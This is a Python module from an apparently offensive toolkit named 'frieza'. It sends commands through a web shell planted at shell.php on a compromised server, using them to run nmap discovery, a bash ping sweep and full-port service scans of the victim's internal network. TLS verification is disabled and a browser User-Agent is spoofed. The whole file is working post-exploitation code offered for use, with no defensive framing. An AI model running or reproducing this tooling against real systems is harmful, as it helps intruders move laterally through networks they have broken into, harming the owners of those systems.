# ============================================================================
# FILE: frieza/modules/network_scanning.py - FULLY FLESHED OUT
# ============================================================================
import requests
import urllib3
from urllib.parse import quote

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class NetworkScanning:
    """Advanced network scanning module."""
    
    def __init__(self, url, print_func=None):
        self.url = url
        self.print_func = print_func or (lambda x, c='white': print(x))
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.shell_url = f"{url}/shell.php"
    
    def scan_network(self, network):
        """
        Scan a network from the compromised host.
        
        Args:
            network: Network to scan (e.g., 192.168.1.0/24)
        
        Returns:
            str: Scan results
        """
        if self.print_func:
            self.print_func(f"  🌐 Scanning network: {network}", 'yellow')
        
        # Try nmap if available
        nmap_result = self._nmap_scan(network)
        if nmap_result:
            return nmap_result
        
        # Fallback to ping sweep
        return self._ping_sweep(network)
    
    def _nmap_scan(self, network):
        """Scan using nmap if available."""
        try:
            command = f"nmap -sn {network}"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=60, verify=False)
            
            if 'Nmap' in response.text:
                if self.print_func:
                    self.print_func("    ✓ Nmap scan complete", 'green')
                return response.text
        except:
            pass
        
        return None
    
    def _ping_sweep(self, network):
        """Ping sweep if nmap unavailable."""
        try:
            # Extract network prefix (e.g., 192.168.1)
            prefix = '.'.join(network.split('.')[:3])
            
            command = f"for i in {{1..254}}; do ping -c 1 -W 1 {prefix}.$i 2>&1 | grep 'bytes from'; done"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=120, verify=False)
            
            if self.print_func:
                self.print_func("    ✓ Ping sweep complete", 'green')
            
            return response.text
        except Exception as e:
            return f"Error: {str(e)}"
    
    def enumerate_services(self, target_ip):
        """Enumerate services on a target."""
        try:
            command = f"nmap -sV -p- {target_ip}"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=120, verify=False)
            return response.text
        except Exception as e:
            return f"Error: {str(e)}"
